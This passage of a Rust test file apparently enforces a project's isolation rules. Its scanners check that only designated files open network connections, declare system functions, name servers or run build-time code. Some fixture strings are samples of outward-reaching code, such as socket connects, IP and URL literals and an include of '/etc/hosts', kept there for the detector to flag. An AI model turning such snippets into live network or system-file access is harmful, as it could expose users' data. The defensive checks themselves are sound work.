        let block = &tokens[open..group_end(&tokens, open).unwrap()];
        for (k, t) in block.iter().enumerate() {
            // (`-> !` is a function that does not return.)
            if t.is("$") || (t.is("!") && !(k > 0 && block[k - 1].is(">"))) {
                out.insert(t.text.to_string());
            } else if t.is("fn") || t.is("static") {
                let named = k + 1 + usize::from(block[k + 1].is("mut"));
                out.insert(name_of(block.get(named)).to_string());
            }
        }
    }
    out.remove("");
    out
}

/// A class of Java's, if a text is the name of one, as a program asks for it that has no Java itself: `c"java/net/Socket"`. (Each
/// of them is in a package, and that in another one.)
fn java_class(t: &Token) -> Option<String> {
    let name = t.text.trim_start_matches(['b', 'c', 'r', '#']).strip_prefix('"')?.trim_end_matches('#').strip_suffix('"')?;
    let name = name.strip_suffix("\\0").unwrap_or(name);
    let is_word = |part: &str| !part.is_empty() && part.chars().all(|c| c.is_ascii_alphanumeric() || "_$".contains(c));
    let ends = t.kind == Kind::Literal && !t.text.starts_with(['"', 'r']);
    (ends && name.split('/').count() > 2 && name.split('/').all(is_word)).then(|| name.to_string())
}

/// What a file reaches for, and how often it says so. `system` are the functions
/// and variables of the system that this file or another one declares.
fn reaches(text: &str, system: &BTreeSet<String>) -> BTreeMap<String, usize> {
    let tokens = lex(text).unwrap();
    let mut out = BTreeMap::new();
    let mut add = |what: String| *out.entry(what).or_insert(0) += 1;
    for (i, t) in tokens.iter().enumerate() {
        let after = |n: usize| tokens.get(i + n);
        let name = name_of(Some(t));
        // (`env!` is replaced when the program is built.)
        if let Some(class) = java_class(t) {
            add(format!("Java's {class}"));
        } else if MODULES.contains(&name) && !after(1).is_some_and(|t| t.is("!")) {
            add(format!("std::{name}"));
        } else if LOOKS.contains(&name) {
            add(format!("Path::{name}"));
        } else if MACROS.contains(&name) {
            add(format!("{name}!"));
        } else if system.contains(name) {
            add(name.to_string());
        } else if name == "Shipped" && after(3).is_some_and(|t| t.is("open")) {
            // `atlas_window::Shipped::open`
            add("a file of the package".to_string());
        } else if name == "atlas_sys" {
            // `atlas_sys::name`, or `atlas_sys::{one, another}` where they are imported.
            let is_path = after(1).is_some_and(|t| t.is(":")) && after(2).is_some_and(|t| t.is(":"));
            let named = match after(3).filter(|_| is_path) {
                Some(t) if t.is("{") => &tokens[i + 4..group_end(&tokens, i + 3).unwrap() - 1],
                Some(t) => core::slice::from_ref(t),
                None => core::slice::from_ref(t),
            };
            let outside = named.iter().filter(|t| !t.is(",") && !HARMLESS.contains(&name_of(Some(t))));
            outside.for_each(|t| add(format!("atlas_sys::{}", t.text)));
        } else if name == "class" && after(1).is_some_and(|t| t.is("(")) && !(i > 0 && tokens[i - 1].is("fn")) {
            // `class(c"Name")`
            let literal = after(2).filter(|t| t.kind == Kind::Literal);
            add(literal.map_or("a class whose name is not written there", |t| t.text.trim_matches(['c', '"'])).to_string());
        }
        // A source file from anywhere, a library, a function under another name.
        if let Some(a) = attribute(&tokens, i).unwrap() {
            let places = a.tokens.windows(2).filter(|w| w[0].is("path") && w[1].is("="));
            places.for_each(|_| add("#[path]".to_string()));
            if a.mentions("link") || a.mentions("link_name") {
                add(a.text());
            }
        }
    }
    let hidden = system_names(text).into_iter().filter(|n| n == "$" || n == "!");
    hidden.for_each(|_| add("something of the system that a macro names".to_string()));
    let named = outside_of_tests(&tokens).filter(|t| name_of(Some(t)) == "std");
    named.for_each(|_| add("std".to_string()));
    out
}

/// The tokens that are not in something behind `#[cfg(test)]`, which cargo builds for a package's own
/// tests only. That ends with its `}`, `;` or `,`, or at the latest with what it is in, as the last field of a
/// structure does. (A comma in `<A, B>` is taken for such an end: then more is looked at, not less.)
fn outside_of_tests<'t, 's>(tokens: &'t [Token<'s>]) -> impl Iterator<Item = &'t Token<'s>> {
    let mut skipped = 0;
    tokens
        .iter()
        .enumerate()
        .filter(move |&(i, _)| {
            if i < skipped {
                return false;
            }
            let Some(for_tests) = attribute(tokens, i).unwrap().filter(|a| !a.inner && a.text() == "cfg(test)") else { return true };
            let mut end = for_tests.end;
            skipped = loop {
                match tokens.get(end).map(|t| t.text) {
                    Some("{") => break group_end(tokens, end).unwrap(),
                    Some("(" | "[") => end = group_end(tokens, end).unwrap(),
                    Some(";" | ",") => break end + 1,
                    Some(")" | "]" | "}") | None => break end,
                    Some(_) => end += 1,
                }
            };
            false
        })
        .map(|(_, t)| t)
}

/// What brings something into the program while it is built, or from where nobody
/// looks: `manifest` is that of a shipped package, `shipped` tells whether a
/// package is shipped as well.
fn build_problems(manifest: &Table, shipped: &dyn Fn(&str) -> bool) -> Vec<String> {
    let tables = |name: &str| -> Vec<&Table> {
        let all = match manifest.get(name) {
            Some(Toml::Array(items)) => items.iter().collect(),
            one => Vec::from_iter(one),
        };
        all.into_iter().filter_map(|t| if let Toml::Table(t) = t { Some(t) } else { None }).collect()
    };
    let mut out = Vec::new();
    for key in ["build", "links"].iter().filter(|k| tables("package").iter().any(|t| t.contains_key(**k))) {
        out.push(format!("`{key}`: a program that runs while this one is built"));
    }
    for target in tables("lib").into_iter().chain(tables("bin")) {
        let types = [target.get("crate-type"), target.get("crate_type")].into_iter().flatten();
        let is_macro = |t: &Toml| matches!(t, Toml::Array(all) if all.contains(&Toml::String("proc-macro".into())));
        if target.contains_key("proc-macro") || target.contains_key("proc_macro") || types.into_iter().any(is_macro) {
            out.push("a macro is a program that runs while this one is built".to_string());
        }
        match target.get("path") {
            None => {}
            Some(Toml::String(path)) if path.starts_with("src/") && !path.contains("..") => {}
            Some(path) => out.push(format!("source code outside of `src`: {path:?}")),
        }
    }
    for (section, name, _) in dependencies(manifest) {
        if !section.contains("dev") && !shipped(name) {
            out.push(format!("[{section}] {name}: not a package that is looked at"));
        }
    }
    out
}

#[test]
fn e2e_the_program_reaches_outside_in_known_places_only() {
    // The check itself first.
    let found = |text: &str| reaches(text, &system_names(text)).into_keys().collect::<Vec<_>>();
    assert_eq!(found("use std::{fs::File, io}; fn f() { std::net::TcpStream::connect(a) }"), ["std", "std::fs", "std::net"]);
    assert_eq!(found("unsafe extern \"C\" { fn socket(a: i32) -> i32; static errno: i32; }"), ["errno", "socket"]);
    assert_eq!(found("unsafe extern \"C\" { fn abort() -> !; }"), ["abort"]);
    assert_eq!(found("fn f() { class(c\"NSURLSession\"); std::process::Command::new(a) }"), ["NSURLSession", "std", "std::process"]);
    assert_eq!(found("fn f() { io::stdin().read_line(a); env::var(b); }"), ["std::env", "std::stdin"]);
    assert_eq!(found("// std::fs\nextern \"C\" fn f() { offset(\"std::net\"); env!(\"A\") }"), [""; 0]);
    // Forms that an independent review found missing here.
    assert_eq!(found("fn f() { std::r#fs::read(a); std::r#net::TcpStream::connect(b) }"), ["std", "std::fs", "std::net"]);
    assert_eq!(found("fn f() { Path::new(a).exists() || a.read_dir().is_ok() }"), ["Path::exists", "Path::read_dir"]);
    assert_eq!(found("const A: &[u8] = include_bytes!(\"/etc/hosts\"); include!(\"a.in\");"), ["include!", "include_bytes!"]);
    assert_eq!(found("use core::arch::asm as say; fn f() { say!(\"svc 0\") }"), ["asm!"]);
    assert_eq!(found("#[path = \"../a.rs\"] mod a; #[cfg_attr(unix, path = \"b.rs\")] mod b;"), ["#[path]"]);
    assert_eq!(found("unsafe extern { fn open(a: *const u8) -> i32; static mut r#environ: i32; }"), ["environ", "open"]);
    assert_eq!(
        found("#[link(name = \"c\")] unsafe extern \"C\" { #[link_name = \"socket\"] safe fn harmless(); }"),
        ["harmless", "link(name=\"c\")", "link_name=\"socket\""]
    );
    // (Behind a condition a library was not seen before one was there.)
    assert_eq!(
        found("#[cfg_attr(unix, link(name = \"z\"))] unsafe extern \"C\" { fn inflate(); }"),
        ["cfg_attr(unix,link(name=\"z\"))", "inflate"]
    );
    assert_eq!(found("extern \"C\" { declare!(socket); }"), ["something of the system that a macro names"]);
    assert_eq!(found("extern \"C\" { $(fn $name();)* }"), ["something of the system that a macro names"]);
    assert_eq!(found("fn class(name: &CStr) {} fn f() { class(SESSION) }"), ["a class whose name is not written there"]);
    // A class of Java's, however the text ends, and what is none.
    assert_eq!(
        found("fn f() { a(c\"java/net/Socket\"); b(b\"java/net/URL\\0\"); c(cr#\"dalvik/system/A$b\"#); }"),
        ["Java's dalvik/system/A$b", "Java's java/net/Socket", "Java's java/net/URL"]
    );
    assert_eq!(found("fn f() { a(c\"text/plain\"); b(c\"/proc/self/maps\"); c(c\"(Ljava/net/URL;)V\"); d(\"a/b/c\"); }"), [""; 0]);
    // What `atlas_sys` has: by its path, and where names are taken out of it.
    assert_eq!(found("fn f() { atlas_sys::read_file(a, 1); atlas_sys::Path::from(b); atlas_sys::println!(); }"), ["atlas_sys::read_file"]);
    assert_eq!(found("use atlas_sys::{Path, File, args}; use atlas_sys::*;"), ["atlas_sys::*", "atlas_sys::File", "atlas_sys::args"]);
    assert_eq!(found("use atlas_sys as sys;"), ["atlas_sys::atlas_sys"]);
    // The standard library, but not in what is built for tests only.
    assert_eq!(found("use std::vec; #[cfg(panic = \"unwind\")] extern crate std;"), ["std"]);
    assert_eq!(found("#[cfg(test)] use std::vec; #[cfg(test)] mod tests { use std::vec; mod more { use std::vec; } }"), [""; 0]);
    assert_eq!(reaches("#[cfg(test)] mod tests {} use std::vec; #[cfg(any(test, a))] mod b { use std::vec; }", &BTreeSet::new())["std"], 2);
    // Where something for tests has neither `;` nor `}` of its own, it ends all the same.
    for before in ["struct A { #[cfg(test)] a: u8 }", "struct A { #[cfg(test)] a: [u8; 2], b: u8 }", "fn a(#[cfg(test)] a: u8) {}", ""] {
        assert_eq!(found(&format!("{before} extern crate std as own;")), ["std"], "{before}");
    }
    assert_eq!(found("fn a(#[cfg(test)] a: u8) -> std::vec::Vec<u8> { b() }"), ["std"]);
    assert_eq!(found("#[cfg(test)] #[inline] fn a(a: [u8; 2]) -> [u8; 2] { std::vec::Vec::new() }"), [""; 0]);
    // How often counts, and what another file declares.
    let system = BTreeSet::from(["dlsym".to_string()]);
    assert_eq!(reaches("fn f() { dlsym(a, b); g(dlsym) }", &system), BTreeMap::from([("dlsym".to_string(), 2)]));
    assert_eq!(reaches("use std::fs; pub use std::fs::read as fetch;", &system)["std::fs"], 2);
    let problems = |text| build_problems(&parse_toml(text).unwrap(), &|name| name == "here");
    assert_eq!(
        problems("[lib]\npath = \"src/lib.rs\"\n[dependencies]\nhere.workspace = true\n[dev-dependencies]\ne2e.workspace = true"),
        [""; 0]
    );
    for (bad, why) in [
        ("[package]\nbuild = \"src/make.rs\"", "`build`: a program"),
        ("[package]\nlinks = \"z\"", "`links`: a program"),
        ("[lib]\nproc-macro = true", "a macro is a program"),
        ("[lib]\ncrate-type = [\"proc-macro\"]", "a macro is a program"),
        ("[lib]\npath = \"../a.rs\"", "source code outside"),
        ("[[bin]]\nname = \"a\"\n[[bin]]\nname = \"b\"\npath = \"src/../../b.rs\"", "source code outside"),
        ("[dependencies]\ne2e.workspace = true", "[dependencies] e2e: not a package"),
        ("[target.'cfg(unix)'.dependencies]\ne2e.workspace = true", "e2e: not a package"),
    ] {
        let found = problems(bad);
        assert!(found.len() == 1 && found[0].contains(why), "expected `{why}` for {bad}, got {found:?}");
    }

    // Everything of a package is shipped but what cargo builds for its tests.
    let root = root();
    let all = files(&root, &|f| f.starts_with("crates/"));
    let packages = package_dirs(&root, &all);
    assert!(packages.len() >= 14, "package discovery is broken: {packages:?}");
    let for_tests = |f: &str| ["tests", "benches", "examples"].iter().any(|d| packages.iter().any(|p| f.starts_with(&format!("{p}/{d}/"))));
    let sources: Vec<(&String, String)> = all.iter().filter(|f| f.ends_with(".rs") && !for_tests(f)).map(|f| (f, read(&root, f))).collect();
    assert!(sources.len() >= 20, "{sources:?}");
    let system = sources.iter().filter(|(f, _)| *f != SYSTEM).flat_map(|(_, text)| system_names(text)).collect();
    let actual: Vec<_> = sources.iter().map(|(f, text)| (f.to_string(), reaches(text, &system))).filter(|(_, r)| !r.is_empty()).collect();
    let known: Vec<(String, BTreeMap<String, usize>)> =
        REACHES.iter().map(|(f, r)| (f.to_string(), r.iter().map(|&(what, times)| (what.to_string(), times)).collect())).collect();
    assert_eq!(actual, known, "CLAUDE.md rule 9: what the program reaches for, and what it is known to");
    let declared = system_names(&read(&root, SYSTEM));
    let listed: BTreeSet<String> = FUNCTIONS.split_whitespace().map(str::to_string).collect();
    assert_eq!(declared, listed, "CLAUDE.md rule 9: what `atlas_sys` has of the system, and what it is known to");

    let mut problems = Vec::new();
    // One crate for everything in general, so that there is one place where it can go wrong.
    let asks = |text: &str| !system_names(text).is_empty() || reaches(text, &BTreeSet::new()).keys().any(|k| k.contains("link"));
    assert!(asks("unsafe extern \"C\" { fn time(at: *mut i64) -> i64; }") && asks("#[link(name = \"c\")] unsafe extern \"C\" {}"));
    for (file, _) in sources.iter().filter(|(f, text)| asks(text) && !ASKING.iter().any(|p| f.starts_with(p))) {
        problems.push(format!("{file}: declares something of the system, which only {ASKING:?} do"));
    }
    // Without the standard library, but in a package's own tests. It is said before the first item: in a module it says
    // nothing of the crate.
    let without_std = |text: &str| {
        let (tokens, mut i, mut without) = (lex(text).unwrap(), 0, false);
        while let Some(a) = attribute(&tokens, i).unwrap().filter(|a| a.inner) {
            without |= ["no_std", "cfg_attr(not(test),no_std)"].contains(&a.text().as_str());
            i = a.end;
        }
        without
    };
    assert!(without_std("//! A crate.\n#![forbid(unsafe_code)]\n#![no_std]\nmod a;"));
    for with in ["// #![no_std]\n#![cfg_attr(test, no_std)]", "mod a { #![no_std] }", "#[a] mod a { #![no_std] }"] {
        assert!(!without_std(with), "{with}");
    }
    for p in &packages {
        let manifest = read(&root, &format!("{p}/Cargo.toml"));
        for (file, _) in sources.iter().filter(|(f, text)| is_crate_root(p, f, &manifest) && !without_std(text)) {
            problems.push(format!("{file}: has the standard library: begin with `#![cfg_attr(not(test), no_std)]`"));
        }
        if all.contains(&format!("{p}/build.rs")) {
            problems.push(format!("{p}/build.rs: a program that runs while this one is built"));
        }
        let manifest = parse_toml(&read(&root, &format!("{p}/Cargo.toml"))).unwrap_or_else(|e| panic!("{p}: {e}"));
        let found = build_problems(&manifest, &|name| packages.contains(&format!("crates/{name}")));
        problems.extend(found.into_iter().map(|why| format!("{p}/Cargo.toml: {why}")));
    }
    assert!(problems.is_empty(), "CLAUDE.md rule 9:\n  {}", problems.join("\n  "));
}

/// The one file that knows whom the program may ask, and for what (`docs/parts/ask.md`).
const ASK: &str = "crates/atlas_gate/src/ask.rs";

/// How an answer begins, which the one who reads it has to know. Nobody else may have HTTP's name.
const ANSWER: (&str, &str) = ("crates/atlas_gate/src/http.rs", "b\"HTTP/1.1 \"");

/// The names of files that the program has in its texts, by their ends. No server's name ends like this.
const FILES: [&str; 8] = ["dylib", "heights", "letters", "lights", "mosaic", "names", "png", "strokes"];
/// And those whose ends a server's name could have as well, and what Android calls the options.
const NAMES: [&str; 4] = ["c.rs", "debug.atlas", "libvulkan.so", "sys.md"];

/// What Android calls what it knows of a phone: who made it, its name, its version of Android and its chip. The
/// log of a phone begins with them. They look like names of servers, but are only ever looked up in the phone's own
/// memory (`__system_property_get`). So these four may stand there, whole, in the one folder that asks for them.
const OF_A_PHONE: [&str; 4] = ["ro.board.platform", "ro.build.version.release", "ro.product.manufacturer", "ro.product.model"];
const ASKS_THE_PHONE: &str = "crates/atlas_window/src/android/";

/// What Android calls it if something is to be handed on, and what that is. They are names within the phone, too, compared with
/// Android's own, and stand whole in the one file with all that Java is asked for.
const HANDED_ON: [&str; 2] = ["android.intent.action.SEND", "android.intent.extra.STREAM"];
const ASKS_JAVA: &str = "crates/atlas_window/src/ndk/java.rs";

/// Whether a text might lead to somebody else. It does if it has one of these in it: the beginning of an
/// address; words with points between them, the last of which has two letters or more, as the names of all
/// servers have (unless it is a known file); four numbers with points between them; HTTP's name, or the line
/// with which a request names the server.
fn leads_away(literal: &str) -> bool {
    let text = literal.to_ascii_lowercase();
    let is_name = |word: &str| {
        let Some((before, end)) = word.rsplit_once('.') else { return false };
        let letters = end.len() >= 2 && end.starts_with(|c: char| c.is_ascii_alphabetic());
        letters && !before.is_empty() && !FILES.contains(&end) && !NAMES.contains(&word)
    };
    let is_number = |word: &str| word.split('.').count() == 4 && word.split('.').all(|part| part.parse::<u8>().is_ok());
    let mut words = text.split(|c: char| !(c.is_ascii_alphanumeric() || "._-".contains(c))).map(|word| word.trim_matches('.'));
    ["://", "http/", "host:"].iter().any(|mark| text.contains(mark)) || words.any(|word| is_name(word) || is_number(word))
}

/// Whom the program may ask is written in one file. It needs nothing of anybody: it reaches for nothing
/// (above), and has nothing but Rust's own library without a system, not even the rest of its crate. So who
/// has read it has read everything.
#[test]
fn e2e_nobody_else_knows_whom_to_ask() {
    for address in [
        "\"https://a.b\"",
        "b\"kp.gfz.de\"",
        "c\"data.ecmwf.int:443\"",
        "\"Host: Example.ORG\\r\\n\"",
        "\"GET / HTTP/1.1\"",
        "\"HTTP/1.1\"",
        "b\"HTTP/1.1 \"",
        "\"host: {}\"",
        "\"a.museum\"",
        "\"tiles.example.xn--p1ai\"",
        "\"ask some.server.rs.\"",
        "\"192.168.0.1\"",
        "\"at 10.0.0.1:80\"",
    ] {
        assert!(leads_away(address), "{address}");
    }
    for other in [
        "\"land.mosaic\"",
        "\"libvulkan.so.1\"",
        "\"{:.2} from {}.\"",
        "\"a file. No.\"",
        "\".de\"",
        "\"main\"",
        "\"e.g.\"",
        "\"1.2.3\"",
        "\"by HTTPS to {}\"",
    ] {
        assert!(!leads_away(other), "{other}");
    }
    let root = root();
    let all = files(&root, &|f| f.starts_with("crates/") && f.contains("/src/") && f.ends_with(".rs"));
    let (mut here, mut answers, mut of_a_phone, mut handed_on, mut elsewhere) = (0, 0, BTreeSet::new(), BTreeSet::new(), Vec::new());
    let is_whole = |t: &Token, name: &str| [format!("b\"{name}\""), format!("c\"{name}\"")].iter().any(|whole| whole == t.text);
    for file in &all {
        let asks_the_phone = file.starts_with(ASKS_THE_PHONE);
        let text = read(&root, file);
        let tokens = lex(&text).unwrap();
        for t in outside_of_tests(&tokens).filter(|t| t.kind == Kind::Literal && leads_away(t.text)) {
            if file == ASK {
                here += 1;
            } else if (file.as_str(), t.text) == ANSWER {
                answers += 1;
            } else if let Some(name) = OF_A_PHONE.iter().find(|name| asks_the_phone && is_whole(t, name)) {
                of_a_phone.insert(*name);
            } else if let Some(name) = HANDED_ON.iter().find(|name| file == ASKS_JAVA && is_whole(t, name)) {
                handed_on.insert(*name);
            } else {
                elsewhere.push(format!("{file}:{}: {}", t.line, t.text));
            }
        }
    }
    assert!(here >= 2, "{ASK} knows nobody: this looks in the wrong place");
    assert!(elsewhere.is_empty(), "CLAUDE.md rule 9: only {ASK} may know whom to ask:\n  {}", elsewhere.join("\n  "));
    assert_eq!(answers, 1, "how an answer begins stands in one place");
    assert_eq!(of_a_phone.len(), OF_A_PHONE.len(), "nobody asks for the others: {of_a_phone:?}");
    assert_eq!(handed_on.len(), HANDED_ON.len(), "nobody needs the other: {handed_on:?}");

    // Nothing of its crate or of another one of ours, and of Rust's libraries only the two that know no system.
    let of_others = |text: &str| -> Vec<String> {
        let tokens = lex(text).unwrap();
        let ours: Vec<&Token> = outside_of_tests(&tokens).filter(|t| t.kind == Kind::Word).collect();
        let named = ours
            .iter()
            .map(|t| name_of(Some(t)))
            .filter(|name| ["crate", "super", "std", "extern", "mod"].contains(name) || name.starts_with("atlas"));
        let used = ours
            .windows(2)
            .filter(|two| two[0].is("use"))
            .map(|two| name_of(Some(two[1])))
            .filter(|name| !["alloc", "core"].contains(name));
        named.chain(used).map(str::to_string).collect()
    };
    assert_eq!(of_others("use crate::a; use atlas_sys::b; fn f() { super::c() }"), ["crate", "atlas_sys", "super", "crate", "atlas_sys"]);
    assert_eq!(of_others("use alloc::format; use core::fmt; #[cfg(test)] mod t { use super::*; }"), [""; 0]);
    let text = read(&root, ASK);
    assert_eq!(of_others(&text), [""; 0], "{ASK} needs somebody else");
}

/// The one file from which something is sent to somebody.
const WIRE: &str = "crates/atlas_live/src/wire.rs";
/// Where the system does it, for whoever says to whom and what.
const CONNECTION: &str = "crates/atlas_sys/src/connection.rs";
/// Where Java does it, on a phone, and all that it is asked for there.
const CONNECTION_OF_JAVA: &str = "crates/atlas_sys/src/java/connection.rs";
const NAMES_OF_JAVA: &str = "crates/atlas_sys/src/java/names.rs";

/// What stands between the brackets of each call of a function, without spaces.
fn handed_over(text: &str, function: &str) -> Vec<String> {
    let tokens = lex(text).unwrap();
    let calls = (0..tokens.len())
        .filter(|&i| tokens[i].is(function) && tokens.get(i + 1).is_some_and(|t| t.is("(")) && !(i > 0 && tokens[i - 1].is("fn")));
    calls.map(|i| tokens[i + 2..group_end(&tokens, i + 1).unwrap() - 1].iter().map(|t| t.text).collect()).collect()
}

/// Nothing else can leave the program than what stands in `ask.rs`: the function that sends something takes any text for
/// anybody, and is called in one place, which has nothing but an `Ask` to say. And that is all there is: nobody else has the
/// functions of the system for it.
#[test]
fn e2e_one_place_sends_and_only_what_may_be_asked() {
    let two = "fn send(a: u8) {} fn f() { send(a.b( c ), 1); x::send() }";
    assert_eq!(handed_over(two, "send"), ["a.b(c),1", ""]);
    let root = root();
    let sources: Vec<(String, String)> = files(&root, &|f| f.starts_with("crates/") && f.contains("/src/") && f.ends_with(".rs"))
        .into_iter()
        .map(|file| (file.clone(), read(&root, &file)))
        .collect();
    let calls = |function: &str| -> Vec<(&str, String)> {
        let all = sources.iter().flat_map(|(file, text)| handed_over(text, function).into_iter().map(move |what| (file.as_str(), what)));
        all.collect()
    };
    // (That `atlas_sys::https` is not taken anywhere under another name is in the list above.)
    let from_an_ask = "ask.source().about().host,ask.text().as_bytes(),room,limit,wanted";
    let by_java = format!("java,me,{from_an_ask}");
    assert_eq!(calls("https"), [(WIRE, by_java), (WIRE, from_an_ask.to_string())], "CLAUDE.md rule 9: what is sent, and by whom");
    let send = "self.connection,data,c::_nw_content_context_default_message,true,then.at()";
    assert_eq!(calls("nw_connection_send"), [(CONNECTION, send.to_string())]);
    assert_eq!(calls("nw_endpoint_create_host"), [(CONNECTION, "exchange.host.as_ptr().cast(),PORT.as_ptr()".to_string())]);
    for (file, text) in sources.iter().filter(|(file, _)| ![SYSTEM, CONNECTION].contains(&file.as_str())) {
        let of_a_connection = |t: &&Token| ["nw_", "sec_", "SecTrust"].iter().any(|begin| name_of(Some(t)).starts_with(begin));
        let tokens = lex(text).unwrap();
        assert!(!tokens.iter().any(|t| of_a_connection(&t)), "{file}: makes a connection of its own");
    }
    // The same by Java: whom it looks for, who the server has to be, and what it gets, whichever of the ways to ask it is taken. Whatever
    // else Java is asked for there does not take a text, and nobody else has these names (above).
    let of_java: Vec<(&str, String)> = ["ask", "call", "number", "one"].iter().flat_map(|how| calls(how)).collect();
    let handed = |member: &str| -> Vec<(&str, &str)> {
        let begin = format!("&{member},");
        of_java.iter().filter_map(|(file, what)| Some((*file, what.strip_prefix(&begin)?))).collect()
    };
    for (member, what) in [
        ("ADDRESSES", "NONE,&[thing(host)]"),
        ("DOOR", "NONE,&[thing(java.place(places,n)?),number(PORT)]"),
        ("SECRET_ON_TOP", "factory,&[thing(socket),thing(host),number(PORT),yes()]"),
        ("WRITE", "to,&[thing(text)]"),
    ] {
        assert_eq!(handed(member), [(CONNECTION_OF_JAVA, what)], "CLAUDE.md rule 9: what Java is asked for, {member}");
    }
    let there = read(&root, CONNECTION_OF_JAVA);
    let texts = ["&errand.host", "b\"TLS\\0\"", "b\"HTTPS\\0\"", "text"];
    assert_eq!(
        (handed_over(&there, "text"), handed_over(&there, "bytes")),
        (texts.map(String::from).to_vec(), vec!["&errand.text".to_string()])
    );
    // Who has it asked. (That this one does nothing until somebody has said `--live`, or on a phone has turned it on, is what `live.rs`
    // and `internet_switch.rs` in `crates/atlas_app/tests` are about.)
    let asks = |text: &str| lex(text).unwrap().iter().any(|t| t.is("Https"));
    let who: Vec<&str> = sources.iter().filter(|(_, text)| asks(text)).map(|(file, _)| file.as_str()).collect();
    assert_eq!(
        who,
        ["crates/atlas_app/src/live.rs", "crates/atlas_live/src/lib.rs", WIRE],
        "CLAUDE.md rule 9: who lets the program ask somebody"
    );
    // And there is one of it: one place starts it, and whoever has that is there once for the window and once for a single picture.
    let made = |of: &[&str]| -> Vec<(&str, usize)> {
        let count = |text: &str| lex(text).unwrap().windows(of.len()).filter(|it| it.iter().zip(of).all(|(t, of)| t.is(of))).count();
        sources.iter().map(|(file, text)| (file.as_str(), count(text))).filter(|(_, count)| *count > 0).collect()
    };
    let (window, one_picture) = ("crates/atlas_app/src/fly.rs", "crates/atlas_app/src/lib.rs");
    assert_eq!(made(&["Live", ":", ":", "start"]), [("crates/atlas_app/src/live.rs", 1)], "who has somebody asked");
    let outside: Vec<_> = made(&["Lights", ":", ":", "new"]).into_iter().filter(|(file, _)| !file.ends_with("/live.rs")).collect();
    assert_eq!(outside, [(window, 1), (one_picture, 1)], "who shows what they say");
}

/// What a test opens is for this machine only, also for a moment: whoever is in the same network could talk to it. (What the system's
/// server opens is looked at while it runs: `near.rs`.)
#[test]
fn e2e_tests_open_nothing_to_others() {
    let opens = |text: &str| -> Vec<String> {
        let code: String = lex(text).unwrap().iter().map(|t| t.text).collect();
        code.split("::bind(").skip(1).map(|rest| rest.split(')').next().unwrap().to_string()).collect()
    };
    let two = "fn f() { TcpListener::bind(\"127.0.0.1:0\"); UdpSocket :: bind( (\"0.0.0.0\", 1) ) } // ::bind(x)";
    assert_eq!(opens(two), ["\"127.0.0.1:0\"", "(\"0.0.0.0\",1"]);
    let root = root();
    let mut seen = 0;
    for file in files(&root, &|f| f.ends_with(".rs") && f != "tests/e2e/tests/rules.rs") {
        for door in opens(&read(&root, &file)) {
            assert_eq!(door, "\"127.0.0.1:0\"", "{file}: others could get to it");
            seen += 1;
        }
    }
    assert!(seen >= 3, "{seen}: they are not found any more");
}

/// The functions in which the driver is told what to answer, as in `"vkAllocateMemory 2 1 -2"`.
fn answering(text: &str) -> Vec<String> {
    let tokens = lex(text).unwrap();
    let (mut out, mut i) = (Vec::new(), 0);
    while let Some(begin) = (i..tokens.len()).find(|&k| tokens[k].is("fn")) {
        let body = (begin..tokens.len()).find(|&k| tokens[k].is("{")).unwrap();
        i = group_end(&tokens, body).unwrap();
        if tokens[body..i].iter().any(|t| t.text.starts_with("\"vk") && t.text.contains(' ')) {
            out.push(tokens[begin + 1].text.to_string());
        }
    }
    out
}

/// Cargo builds the program for tests in another way than it ships. So every test that starts it lets itself be
/// told which one, and `ships` in xtask runs it a second time, with the one that ships. It leaves out those that have the
/// driver answer something wrong, which only a build for tests can do. Both lists are in xtask, and have to be complete.
#[test]
fn e2e_what_ships_can_be_tested() {
    let (root, start) = (root(), "e2e::program(env!(\"CARGO_BIN_EXE_atlas\"))");
    let (mut starts, mut starting, mut answered) = (0, BTreeSet::new(), BTreeSet::new());
    for file in files(&root, &|f| f.ends_with(".rs")) {
        let text = read(&root, &file);
        // (These are tools of the tests' and never ship.)
        let of_tests = ["\"CARGO_BIN_EXE_phones\"", "\"CARGO_BIN_EXE_asks\"", "\"CARGO_BIN_EXE_asks_by_java\""];
        let ships = |name: &str| name.starts_with("\"CARGO_BIN_EXE_") && !of_tests.contains(&name);
        let by_name = lex(&text).unwrap().iter().filter(|t| ships(t.text)).count();
        // (A test of the other program has no engine at hand, nor what comes with it. So it has that function itself.)
        let asked = if file == "tests/ends/tests/ends.rs" {
            text.matches("(\"ATLAS_PROGRAMS\").map_or(").count()
        } else {
            text.matches(start).count()
        };
        assert_eq!(by_name, asked, "{file}: starts the program without asking which one, `{start}`");
        starts += by_name;
        if by_name > 0 {
            answered.extend(answering(&text));
            starting.insert(file);
        }
    }
    assert!(starts >= 15 && starting.len() >= 6, "nobody starts the program any more: {starts} times in {starting:?}");
    assert_eq!(answering("fn a() { b(\"vkA\"); } fn c() { d(\"vkA 1 1 -2\"); fn e() {} } fn f() {}"), ["c"]);

    let runner = read(&root, "xtask/src/main.rs");
    let tokens = lex(&runner).unwrap();
    // What is in the brackets that come first after a name and what follows it.
    let within = |what: &str, name: &str, then: &str, open: &str| {
        let named = (1..tokens.len()).find(|&i| tokens[i - 1].is(what) && tokens[i].is(name));
        let named = named.unwrap_or_else(|| panic!("xtask has no {what} {name}"));
        let after = (named..tokens.len()).find(|&i| tokens[i].is(then)).unwrap();
        let open = (after..tokens.len()).find(|&i| tokens[i].is(open)).unwrap();
        &tokens[open + 1..group_end(&tokens, open).unwrap() - 1]
    };
    let listed = |name: &str| -> BTreeSet<String> {
        within("const", name, "=", "[").iter().filter(|t| !t.is(",")).map(|t| t.text.trim_matches('"').to_string()).collect()
    };
    assert_eq!(starting, listed("STARTING"), "the files with tests that start a program, and those that xtask knows");
    assert_eq!(answered, listed("ANSWERED"), "the tests that have the driver answer something, and those that xtask knows");
    for (function, calls) in [("ci", "ships"), ("tests", "ships"), ("ships", "STARTING"), ("ships", "ANSWERED")] {
        assert!(within("fn", function, ")", "{").iter().any(|t| t.is(calls)), "`{function}` in xtask does without `{calls}`");
    }
}

/// Test files run beside each other (`xtask/src/beside.rs`). What measures how long something takes would say there how
/// busy the machine is, and so it runs alone. Whoever asks for a time, or has a window go by the clock, has to be in
/// the list of these, his file or he himself, and only tests may be in it.
#[test]
fn e2e_what_measures_time_runs_alone() {
    let (root, asks) = (root(), ["elapsed", "gpu_ns", "gpu_wait_ns"]);
    let runner = read(&root, "xtask/src/beside.rs");
    let tokens = lex(&runner).unwrap();
    // (Those that take long are in a list, too. The names in it have to be right as well.)
    let [alone, long] = ["ALONE", "LONG"].map(|name| -> BTreeSet<&str> {
        let list = (1..tokens.len()).find(|&i| tokens[i - 1].is("const") && tokens[i].is(name)).expect("xtask has these lists");
